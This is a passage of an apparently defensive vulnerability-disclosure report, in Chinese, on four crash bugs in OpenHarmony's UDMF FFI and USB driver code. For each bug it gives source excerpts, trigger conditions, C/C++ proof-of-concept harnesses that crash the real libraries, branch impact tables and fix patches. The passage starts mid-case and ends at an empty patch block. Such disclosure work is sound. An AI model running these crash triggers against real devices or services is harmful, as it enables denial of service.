FfiUDMFFileSetDetails 仅检查 record.keys.size == record.values.size（L111），随后在 L121-125 循环 `std::string key{record.keys.head[i]}; std::string value{record.values.head[i]};`，未校验 keys.head/values.head 是否为空；传 {NULL,1}/{NULL,1} 时第一个元素即解引用空指针。FfiUDMFTextSetDetails（L183-202）同形。上游 master 仍同形无修复。

**触发条件**：先用 FfiUDMFUnifiedRecordConstructorwithOnlyType("general.file") 取得合法 CUnifiedRecord id（返回 1）；再调用 FfiUDMFFileSetDetails(id, CRecord{keys={nullptr,1}, values={nullptr,1}})。对照：keys={"k"}, values={"v"} 返回 0。

**影响路径**：FfiUDMFFileSetDetails（L109）/ FfiUDMFTextSetDetails（L183）；记录 id 经 FfiUDMFUnifiedRecordConstructorwithOnlyType 获取

### 3. PoC 源代码

```c
/* Real-library client for UDMF CJ FFI CRecord details null-head deref.
 *
 * Target: real out/x86_64_virt/distributeddatamgr/udmf/libcj_unified_data_channel_ffi.z.so
 * Functions:
 *   FfiUDMFUnifiedRecordConstructor() -> int64_t id
 *   FfiUDMFFileSetDetails(int64_t id, CRecord record) / FfiUDMFTextSetDetails
 *
 * Both functions only compare keys.size and values.size, then loop
 *   std::string key{record.keys.head[i]}; std::string value{record.values.head[i]};
 * without checking head.  CRecord{keys={nullptr,1}, values={nullptr,1}} dereferences
 * a null pointer inside the loop.
 *
 *   ./client <lib> control  -> keys={"k"}, values={"v"}
 *   ./client <lib> trigger  -> keys={nullptr,1}, values={nullptr,1}
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>

struct CArrString {
    char **head;
    int64_t size;
};
struct CRecord {
    CArrString keys;
    CArrString values;
};

using CtorFn = int64_t (*)();
using CtorTypeFn = int64_t (*)(const char *);
using SetDetailsFn = int64_t (*)(int64_t, CRecord);

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto ctor = reinterpret_cast<CtorFn>(dlsym(h, "FfiUDMFUnifiedRecordConstructor"));
    auto ctor_type = reinterpret_cast<CtorTypeFn>(dlsym(h, "FfiUDMFUnifiedRecordConstructorwithOnlyType"));
    auto set_details = reinterpret_cast<SetDetailsFn>(dlsym(h, "FfiUDMFFileSetDetails"));
    if (ctor_type == nullptr || set_details == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }
    char type[] = "general.file";
    int64_t id = ctor_type(type);
    fprintf(stderr, "[run] FfiUDMFUnifiedRecordConstructorwithOnlyType(\"general.file\") -> id=%lld\n", static_cast<long long>(id));
    if (id < 0) {
        fprintf(stderr, "[run] constructor failed\n");
        return 3;
    }

    char *keys[] = { const_cast<char *>("k") };
    char *values[] = { const_cast<char *>("v") };
    CRecord record;
    if (control) {
        record.keys = { keys, 1 };
        record.values = { values, 1 };
    } else {
        record.keys = { nullptr, 1 };
        record.values = { nullptr, 1 };
    }
    fprintf(stderr, "[run] %s FileSetDetails keys.head=%p keys.size=%lld values.head=%p values.size=%lld\n",
        control ? "control" : "trigger", static_cast<void *>(record.keys.head),
        static_cast<long long>(record.keys.size), static_cast<void *>(record.values.head),
        static_cast<long long>(record.values.size));
    fflush(stderr);
    int64_t ret = set_details(id, record);
    fprintf(stderr, "[run] FfiUDMFFileSetDetails returned %lld\n", static_cast<long long>(ret));
    fflush(stderr);
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/udmf_record_details_null_head/run.sh          # 真库 trigger SIGSEGV exit 139; control exit 0', 'bash tools/harness/repro/udmf_record_details_null_head/run_gdb.sh      # gdb：libcj_unified_data_channel_ffi 0x1c681 = unified_record_ffi.cpp:122']

### 4. 影响分析

**影响的代码模块**：foundation/distributeddatamgr/udmf

**影响的功能模块**：foundation/distributeddatamgr/udmf · interfaces/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 770f34338d05 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 3 = 运行实证 1 + 符号探测 2；not_affected 3；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 FfiUDMFFileSetDetails / FfiUDMFTextSetDetails 的 size 一致性校验之后增加 `if ((record.keys.size > 0 && record.keys.head == nullptr) || (record.values.size > 0 && record.values.head == nullptr)) return ERR_INIT_FAILED;`，并在循环内对 record.keys.head[i] / record.values.head[i] 判空。补丁见 cases/udmf_record_details_null_head/patch.diff（镜像 patches/udmf_record_details_null_head.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_record_ffi.cpp
+++ b/foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_record_ffi.cpp
@@ -112,6 +112,11 @@
         LOGE("Param error. The number of key and value mismatch.");
         return ERR_INIT_FAILED;
     }
+    if ((record.keys.size > 0 && record.keys.head == nullptr) ||
+        (record.values.size > 0 && record.values.head == nullptr)) {
+        LOGE("Param error. The key or value array head is nullptr.");
+        return ERR_INIT_FAILED;
+    }
     auto instance = FFIData::GetData<CUnifiedRecord>(id);
     if (instance == nullptr) {
         LOGE("Get unifiedRecord failed. Instance is null.");
@@ -119,6 +124,10 @@
     }
     std::map<std::string, std::string> details;
     for (int64_t i = 0; i < record.keys.size; i++) {
+        if (record.keys.head[i] == nullptr || record.values.head[i] == nullptr) {
+            LOGE("Param error. The key or value is nullptr.");
+            return ERR_INIT_FAILED;
+        }
         std::string key{record.keys.head[i]};
         std::string value{record.values.head[i]};
         details[key] = value;
@@ -186,6 +195,11 @@
         LOGE("Param error. The number of key and value mismatch.");
         return ERR_INIT_FAILED;
     }
+    if ((record.keys.size > 0 && record.keys.head == nullptr) ||
+        (record.values.size > 0 && record.values.head == nullptr)) {
+        LOGE("Param error. The key or value array head is nullptr.");
+        return ERR_INIT_FAILED;
+    }
     auto instance = FFIData::GetData<CUnifiedRecord>(id);
     if (instance == nullptr) {
         LOGE("Get unifiedRecord failed. Instance is null.");
@@ -193,6 +207,10 @@
     }
     std::map<std::string, std::string> details;
     for (int64_t i = 0; i < record.keys.size; i++) {
+        if (record.keys.head[i] == nullptr || record.values.head[i] == nullptr) {
+            LOGE("Param error. The key or value is nullptr.");
+            return ERR_INIT_FAILED;
+        }
         std::string key{record.keys.head[i]};
         std::string value{record.values.head[i]};
         details[key] = value;

```

---

## udmf-record-null-type

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/distributeddatamgr/udmf |
| 源码文件 | foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_record_ffi.cpp:41-48,59-66（withOnlyType 返回 id；GetType 直接调 instance->GetType()） |
| 关键行号 | [41, 66] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_record_ffi.cpp:41-48,59-66（withOnlyType 返回 id；GetType 直接调 instance->GetType()）` 关键行号 [41, 66]，摘自案例目录 `source_snippet.txt`）：

```c
    }
    return nativeCJUnifiedRecord->GetID();
}

int64_t FfiUDMFUnifiedRecordConstructorwithOnlyType(const char *type)
{
    auto nativeCJUnifiedRecord = FFIData::Create<CUnifiedRecord>(type);
    if (nativeCJUnifiedRecord == nullptr) {
        return -1;
    }
    return nativeCJUnifiedRecord->GetID();
}

int64_t FfiUDMFUnifiedRecordConstructorwithType(const char *type, CJValueType value)
{
    auto nativeCJUnifiedRecord = FFIData::Create<CUnifiedRecord>(type, value);

```

### 2. 漏洞详细描述

FfiUDMFUnifiedRecordConstructorwithOnlyType 调用 FFIData::Create<CUnifiedRecord>(type)；CUnifiedRecord::CUnifiedRecord(const char* type) 在 !type 时仅打印日志并 return，不建立 unifiedRecord_（保持空 shared_ptr）；FFI 仍返回对象 id。之后 FfiUDMFUnifiedRecordGetType(id) → CUnifiedRecord::GetType() 执行 `this->unifiedRecord_->GetType()`（unified_record_impl.cpp:245）解引用空指针 → SIGSEGV。另一入口 FfiUDMFUnifiedRecordConstructorwithType(type, value) 同缺 null 检查（本 PoC 使用 withOnlyType）。

**触发条件**：调用 FfiUDMFUnifiedRecordConstructorwithOnlyType(nullptr) 得到 id=1；再调用 FfiUDMFUnifiedRecordGetType(1)。对照：type="general.file" 时 GetType 返回 "general.file"。

**影响路径**：FfiUDMFUnifiedRecordConstructorwithOnlyType（L41）→ FfiUDMFUnifiedRecordGetType（L59）；实现 CUnifiedRecord 构造与 GetType 在 unified_record_impl.cpp:161,243

### 3. PoC 源代码

```c
/* Real-library client for UDMF CJ FFI null-type record state bug.
 *
 * Target: real libcj_unified_data_channel_ffi.z.so
 *   FfiUDMFUnifiedRecordConstructorwithOnlyType(const char *type) -> id
 *   FfiUDMFUnifiedRecordGetType(int64_t id) -> char*
 *
 * With type == nullptr the constructor logs and returns a valid FFIData id
 * whose CUnifiedRecord::unifiedRecord_ stays nullptr; GetType() then calls
 * unifiedRecord_->GetType() without a null check -> SIGSEGV.
 *
 *   ./client <lib> control  -> type="general.file", GetType returns string
 *   ./client <lib> trigger  -> type=nullptr, GetType dereferences null
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>

using CtorTypeFn = int64_t (*)(const char *);
using GetTypeFn = char *(*)(int64_t);

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto ctor = reinterpret_cast<CtorTypeFn>(dlsym(h, "FfiUDMFUnifiedRecordConstructorwithOnlyType"));
    auto get_type = reinterpret_cast<GetTypeFn>(dlsym(h, "FfiUDMFUnifiedRecordGetType"));
    if (ctor == nullptr || get_type == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }
    char type[] = "general.file";
    int64_t id = ctor(control ? type : nullptr);
    fprintf(stderr, "[run] %s ConstructorwithOnlyType(%s) -> id=%lld\n",
        control ? "control" : "trigger", control ? "\"general.file\"" : "NULL",
        static_cast<long long>(id));
    if (id < 0) {
        fprintf(stderr, "[run] constructor failed\n");
        return 3;
    }
    fflush(stderr);
    char *ret = get_type(id);
    fprintf(stderr, "[run] FfiUDMFUnifiedRecordGetType returned %p (%s)\n",
        static_cast<void *>(ret), ret != nullptr ? ret : "null");
    fflush(stderr);
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/udmf_record_null_type/run.sh          # 真库 trigger SIGSEGV exit 139; control exit 0', 'bash tools/harness/repro/udmf_record_null_type/run_gdb.sh      # gdb：libcj_unified_data_channel_ffi 0x1b2af = unified_record_impl.cpp:245']

### 4. 影响分析

**影响的代码模块**：foundation/distributeddatamgr/udmf

**影响的功能模块**：foundation/distributeddatamgr/udmf · interfaces/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 770f34338d05 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 4 = 运行实证 1 + 符号探测 3；not_affected 2；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 FfiUDMFUnifiedRecordConstructorwithOnlyType / FfiUDMFUnifiedRecordConstructorwithType 入口检查 `if (type == nullptr) return -1;`；并在 CUnifiedRecord::GetType/GetValue 中判 `if (this->unifiedRecord_ == nullptr) return nullptr / CJValueType{};`（构造失败时亦不应建立空状态对象）。补丁见 cases/udmf_record_null_type/patch.diff（镜像 patches/udmf_record_null_type.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_record_ffi.cpp
+++ b/foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_record_ffi.cpp
@@ -40,6 +40,10 @@
 
 int64_t FfiUDMFUnifiedRecordConstructorwithOnlyType(const char *type)
 {
+    if (type == nullptr) {
+        LOGE("CUnifiedRecord failed, type is null.");
+        return -1;
+    }
     auto nativeCJUnifiedRecord = FFIData::Create<CUnifiedRecord>(type);
     if (nativeCJUnifiedRecord == nullptr) {
         return -1;
@@ -49,6 +53,10 @@
 
 int64_t FfiUDMFUnifiedRecordConstructorwithType(const char *type, CJValueType value)
 {
+    if (type == nullptr) {
+        LOGE("CUnifiedRecord failed, type is null.");
+        return -1;
+    }
     auto nativeCJUnifiedRecord = FFIData::Create<CUnifiedRecord>(type, value);
     if (nativeCJUnifiedRecord == nullptr) {
         return -1;
--- a/foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_record_impl.cpp
+++ b/foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_record_impl.cpp
@@ -242,12 +242,20 @@
 
 char *CUnifiedRecord::GetType()
 {
+    if (this->unifiedRecord_ == nullptr) {
+        LOGE("GetType failed, unifiedRecord_ is nullptr.");
+        return nullptr;
+    }
     std::string ret = UtdUtils::GetUtdIdFromUtdEnum(this->unifiedRecord_->GetType());
     return Utils::MallocCString(ret);
 }
 
 CJValueType CUnifiedRecord::GetValue()
 {
+    if (this->unifiedRecord_ == nullptr) {
+        LOGE("GetValue failed, unifiedRecord_ is nullptr.");
+        return CJValueType {};
+    }
     ValueType value = this->unifiedRecord_->GetValue();
     CJValueType cjvalue = ValueType2CJValueType(value);
     return cjvalue;

```

---

## usb-ddk-permission-dangling-fnptr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | drivers/peripheral/usb |
| 源码文件 | drivers/peripheral/usb/ddk_service/common/src/usb_ddk_permission.cpp:36-66（InitVerifyAccessToken：L56 赋值、L58-64 失败分支缺复位） |
| 关键行号 | [56, 87] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-672 |

> 源码片段（`drivers/peripheral/usb/ddk_service/common/src/usb_ddk_permission.cpp:36-66（InitVerifyAccessToken：L56 赋值、L58-64 失败分支缺复位）` 关键行号 [56, 87]，摘自案例目录 `source_snippet.txt`）：

```c
static VerifyAccessTokenFunc g_verifyAccessToken = nullptr;
static GetApiVersion g_getApiVersion = nullptr;
static std::mutex g_mutex;

static void InitVerifyAccessToken()
{
    if (g_verifyAccessToken != nullptr && g_getApiVersion != nullptr) {
        return;
    }

    g_libHandle = dlopen("libusb_ddk_dynamic_library_wrapper.z.so", RTLD_LAZY);
    if (g_libHandle == nullptr) {
        HDF_LOGE("%{public}s dlopen failed: %{public}s", __func__, dlerror());
        return;
    }

    void *funcPtr = dlsym(g_libHandle, "VerifyAccessToken");
    if (funcPtr == nullptr) {
        HDF_LOGE("%{public}s dlsym failed: %{public}s", __func__, dlerror());
        dlclose(g_libHandle);
        g_libHandle = nullptr;
        return;
    }

    g_verifyAccessToken = reinterpret_cast<VerifyAccessTokenFunc>(funcPtr);

    void *getApiVersionPtr = dlsym(g_libHandle, "GetApiVersion");
    if (getApiVersionPtr == nullptr) {
        HDF_LOGE("%{public}s dlsym getApiVersionPtr failed: %{public}s", __func__, dlerror());
        dlclose(g_libHandle);
        g_libHandle = nullptr;
        g_verifyAccessToken = nullptr;
        return;
    }
    g_getApiVersion = reinterpret_cast<GetApiVersion>(getApiVersionPtr);
}

void DdkPermissionManager::Reset()
{

```

### 2. 漏洞详细描述

InitVerifyAccessToken 先 L56 把 dlsym 结果赋给 g_verifyAccessToken，再 L58 dlsym("GetApiVersion")；失败分支 L61-63 dlclose + g_libHandle=nullptr + return，唯独没有把 g_verifyAccessToken 复位（Reset() 里 L71 有这一句）。返回后 VerifyPermission L82 判空放行，L87 调用 g_verifyAccessToken → 已卸载代码段的悬垂函数指针。v7.0 的早退条件已改成 && g_getApiVersion != nullptr，但每次重试都会重新 dlopen/dlclose 并带着悬垂指针返回，缺陷仍在。

**触发条件**：libusb_ddk_dynamic_library_wrapper.z.so 导出 VerifyAccessToken 但不导出 GetApiVersion（wrapper 与服务版本错配）：InitVerifyAccessToken 赋值 g_verifyAccessToken 后 dlsym(GetApiVersion) 失败，dlclose 卸载库且只清 g_libHandle；VerifyPermission 判空为非空后调用该指针，落入已卸载的代码段。

**影响路径**：USB DDK 服务（usb_service/scsi_service 等）的权限检查 → DdkPermissionManager::VerifyPermission(permissionName) → InitVerifyAccessToken → L87 g_verifyAccessToken(callerToken, permissionName)

### 3. PoC 源代码

```c
/* Reproduction driver for usb_ddk_permission dangling function pointer (CWE-672).
 *
 * Case: usb_ddk_permission_dangling_fnptr
 * Defect: drivers/peripheral/usb/ddk_service/common/src/usb_ddk_permission.cpp
 *   v7.0 141a70d8: L56 assigns g_verifyAccessToken; L58-64 dlsym("GetApiVersion")
 *   fails -> dlclose(g_libHandle); g_libHandle = nullptr; return;  (g_verifyAccessToken
 *   is NOT reset) -> VerifyPermission L87 calls the stale pointer.
 *   v5.1/v6.0 have the same failure branch (their early check is the typo
 *   `g_verifyAccessToken != nullptr && g_verifyAccessToken != nullptr`).
 *   gitcode master d2c6600 adds `g_verifyAccessToken = nullptr;` (fixed).
 *
 * This is a C++ source (namespace + std::string); build.sh compiles it with c++.
 * Same as tools/harness/repro/usbddk_dangling/harness.cpp; the wrapper library
 * is a test double built by build.sh (trigger: VerifyAccessToken only).
 */
/* Reproduction driver for usb_ddk_permission dangling function pointer (CWE-672).
 *
 * Case: usb_ddk_permission_dangling_fnptr
 * Defect: drivers/peripheral/usb/ddk_service/common/src/usb_ddk_permission.cpp
 *   L56  g_verifyAccessToken = reinterpret_cast<VerifyAccessTokenFunc>(funcPtr);
 *   L58  void *getApiVersionPtr = dlsym(g_libHandle, "GetApiVersion");
 *   L59  if (getApiVersionPtr == nullptr) {
 *   L61      dlclose(g_libHandle);          // library unloaded
 *   L62      g_libHandle = nullptr;
 *   L63      return;                        // g_verifyAccessToken NOT reset (v7.0, v6.0, v5.1)
 *   L87  int result = g_verifyAccessToken(callerToken, permissionName);  // jump into unmapped code
 *
 * The extracted functions are from gitcode OpenHarmony-7.0-Release 141a70d8
 * (affected). gitcode master d2c6600 adds `g_verifyAccessToken = nullptr;` in
 * the failure branch (fixed).
 *
 * The wrapper library libusb_ddk_dynamic_library_wrapper.z.so is supplied as a
 * test double by build.sh:
 *   lib_trigger/ : exports VerifyAccessToken only  -> dlsym(GetApiVersion) fails
 *   lib_control/ : exports both symbols            -> init succeeds
 */
#include "shim.h"

uint32_t IPCSkeleton::GetCallingTokenID()
{
    return 1;
}

namespace OHOS {
namespace HDI {
namespace Usb {
namespace Ddk {
#include "extracted.inc"
} // namespace Ddk
} // namespace Usb
} // namespace HDI
} // namespace OHOS

int main(void)
{
    printf("[run] DdkPermissionManager::VerifyPermission(\"ohos.permission.USB_MANAGE\")\n");
    fflush(stdout);
    bool ok = OHOS::HDI::Usb::Ddk::DdkPermissionManager::VerifyPermission("ohos.permission.USB_MANAGE");
    printf("[run] returned %d\n", (int)ok);
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/usbddk_dangling/build.sh          # trigger -> SIGSEGV, exit 139', 'bash tools/harness/repro/usbddk_dangling/build.sh control  # returned 1, exit 0']

### 4. 影响分析

**影响的代码模块**：drivers/peripheral/usb

**影响的功能模块**：drivers/peripheral/usb · ddk_service/common/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: ✅ fixed（分支实证：该分支基线已含修复）

（本案例 6 分支：affected 3 = 符号探测 3；not_affected 2；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 getApiVersionPtr == nullptr 分支补 g_verifyAccessToken = nullptr;（或把 g_verifyAccessToken 的赋值推迟到两个 dlsym 都成功之后），恢复不变量：g_libHandle == nullptr 时两个函数指针都为 nullptr。gitcode master d2c6600 已按此修复。见 cases/usb_ddk_permission_dangling_fnptr/patch.diff（镜像 patches/usb_ddk_permission_dangling_fnptr.patch，基线为 v7.0 文件）。

**修复补丁**（`patch.diff`）：
```diff
--- a/drivers/peripheral/usb/ddk_service/common/src/usb_ddk_permission.cpp
+++ b/drivers/peripheral/usb/ddk_service/common/src/usb_ddk_permission.cpp
@@ -60,6 +60,7 @@
         HDF_LOGE("%{public}s dlsym getApiVersionPtr failed: %{public}s", __func__, dlerror());
         dlclose(g_libHandle);
         g_libHandle = nullptr;
+        g_verifyAccessToken = nullptr;
         return;
     }
     g_getApiVersion = reinterpret_cast<GetApiVersion>(getApiVersionPtr);

```

---

## usbfn-cfgmgr-registerprop-null-deref

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | drivers/peripheral/usb |
| 源码文件 | drivers/peripheral/usb/ddk/device/src/usbfn_cfg_mgr.c:1241-1262（UsbFnCfgMgrCheckRegist，形参一级指针） |
| 关键行号 | [1273, 1281] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476, CWE-401 |

> 源码片段（`drivers/peripheral/usb/ddk/device/src/usbfn_cfg_mgr.c:1241-1262（UsbFnCfgMgrCheckRegist，形参一级指针）` 关键行号 [1273, 1281]，摘自案例目录 `source_snippet.txt`）：

```c
    }
    return NULL;
}

static int32_t UsbFnCfgMgrCheckRegist(const struct UsbFnInterface *intf, const struct UsbFnRegistInfo *registInfo,
    uint8_t isDevProp, int32_t isRegist, struct UsbFnCfgPropMgr *fnCfgPropMgr)
{
    if (isRegist != 0) {
        if (isDevProp == 0) {
            return HDF_FAILURE;
        } else {
            fnCfgPropMgr = UsbfnCfgMgrFindPropMgr(intf, registInfo->name);
            if (fnCfgPropMgr == NULL) {
                HDF_LOGE("%{public}s:%{public}s not found", __func__, registInfo->name);
                return HDF_FAILURE;
            }
        }
    } else {
        fnCfgPropMgr = UsbFnMemCalloc(sizeof(struct UsbFnCfgPropMgr));
        if (fnCfgPropMgr == NULL) {
            HDF_LOGE("%{public}s:%{public}d UsbFnMemCalloc failed", __func__, __LINE__);
            return HDF_FAILURE;
        }
    }
    return HDF_SUCCESS;
}

int32_t UsbFnCfgMgrRegisterProp(const struct UsbFnInterface *intf, const struct UsbFnRegistInfo *registInfo)
{
    if (intf == NULL || registInfo == NULL || registInfo->name == NULL) {

```

### 2. 漏洞详细描述

UsbFnCfgMgrCheckRegist 的最后一个形参是一级指针（struct UsbFnCfgPropMgr *），函数内在 find/calloc 分支把结果赋给该形参；因 C 按值传参，调用方 fnCfgPropMgr 仍是 NULL，返回 HDF_SUCCESS 后 L1281 写 fnCfgPropMgr->isDevProp 必崩。且 calloc 的对象每次泄漏（列表唯一插入点永远到不了）。

**触发条件**：用户态下发 USB_SERIAL_REGIST_PROP IOCTL（cdcacm.c:918）→ UsbSerialRegistProp 从 SBuf 读 propName/propValue → UsbFnRegistInterfaceProp → UsbFnCfgMgrRegisterProp：isRegist=0（列表永远空）→ CheckRegist 走 calloc 分支并返回 HDF_SUCCESS → fnCfgPropMgr 仍为 NULL → 写 isDevProp 崩。

**影响路径**：UsbFnRegistInterfaceProp（usbfn_sdk_if.c:230）← cdcacm.c:918 USB_SERIAL_REGIST_PROP ioctl → UsbSerialRegistProp（cdcacm.c:888）

### 3. PoC 源代码

```c
/* Reproduction driver for usbfn_cfg_mgr UsbFnCfgMgrRegisterProp null write (CWE-476).
 *
 * Case: usbfn_cfgmgr_registerprop_null_deref
 * Defect: drivers/peripheral/usb/ddk/device/src/usbfn_cfg_mgr.c:1276-1281
 *         struct UsbFnCfgPropMgr *fnCfgPropMgr = NULL;
 *         UsbFnCfgMgrCheckRegist(intf, registInfo, isDevProp, isRegist, fnCfgPropMgr);
 *           -> assigns its own local copy (find / UsbFnMemCalloc), returns HDF_SUCCESS
 *         fnCfgPropMgr->isDevProp = isDevProp;   // caller's pointer is still NULL
 *
 * Same file as tools/harness/repro/usbfn_cfg/harness.c: it includes the 5
 * functions verbatim (extracted.inc) + DList defs from hdf_dlist.h (shim.h).
 * Build: bash tools/harness/repro/usbfn_cfg/build.sh
 */
/* Equivalent ASan harness for usbfn_cfg_mgr.c:1264 UsbFnCfgMgrRegisterProp.
 *
 * Defect (CWE-476 + CWE-401): UsbFnCfgMgrRegisterProp declares
 *   struct UsbFnCfgPropMgr *fnCfgPropMgr = NULL;              (L1273)
 * and passes it *by value* to UsbFnCfgMgrCheckRegist(), which assigns its own
 * local copy (find / UsbFnMemCalloc) and returns HDF_SUCCESS. The caller's
 * pointer stays NULL, and L1281 does fnCfgPropMgr->isDevProp = isDevProp.
 *
 * This harness compiles the two functions + their helpers verbatim
 * (extracted.inc). Only stdout/hilog/OSAL are shims.
 *
 *   ./build.sh            trigger: name = non-dev prop (isRegist=0 -> calloc branch)
 *   ./build.sh control    control: name = device descriptor prop (isDevProp=1,
 *                         isRegist->0 still goes calloc branch too... see below)
 */
#include "shim.h"

#define USBDEV_SUBCLASS "bDeviceSubClass"

static struct DListHead g_cfgEntry = {0};

#include "extracted.inc"

int main(int argc, char **argv)
{
    int control = (argc > 1 && strcmp(argv[1], "control") == 0);
    static char ifaceStorage[64];     /* UsbFnInterface is opaque here; only its address is used */
    const struct UsbFnInterface *iface = (const struct UsbFnInterface *)ifaceStorage;
    struct UsbFnRegistInfo ri;
    memset(&ri, 0, sizeof(ri));
    ri.name = control ? NULL : "myProp";   /* control: guard path (name == NULL -> HDF_FAILURE) */
    ri.value = "1";

    fprintf(stderr, "[run] UsbFnCfgMgrRegisterProp(name=%s value=%s)\n",
            ri.name ? ri.name : "(NULL)", ri.value);
    fflush(stderr);
    int32_t ret = UsbFnCfgMgrRegisterProp(iface, &ri);
    fprintf(stderr, "[run] returned %d\n", ret);
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/usbfn_cfg/build.sh          # trigger -> ASan SEGV 0x88 WRITE', 'bash tools/harness/repro/usbfn_cfg/build.sh control  # guard path -> returned -1, exit 0']

### 4. 影响分析

**影响的代码模块**：drivers/peripheral/usb

**影响的功能模块**：drivers/peripheral/usb · ddk/device/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 c4579da480cc 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 4 = 运行实证 1 + 符号探测 3；not_affected 2；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

把 UsbFnCfgMgrCheckRegist 的出参改为二级指针（struct UsbFnCfgPropMgr **fnCfgPropMgr），函数内解引用赋值，调用处传 &fnCfgPropMgr；或改为返回值返回指针。见 cases/usbfn_cfgmgr_registerprop_null_deref/patch.diff（镜像 patches/usbfn_cfgmgr_registerprop_null_deref.patch）。

**修复补丁**（`patch.diff`）：
```diff
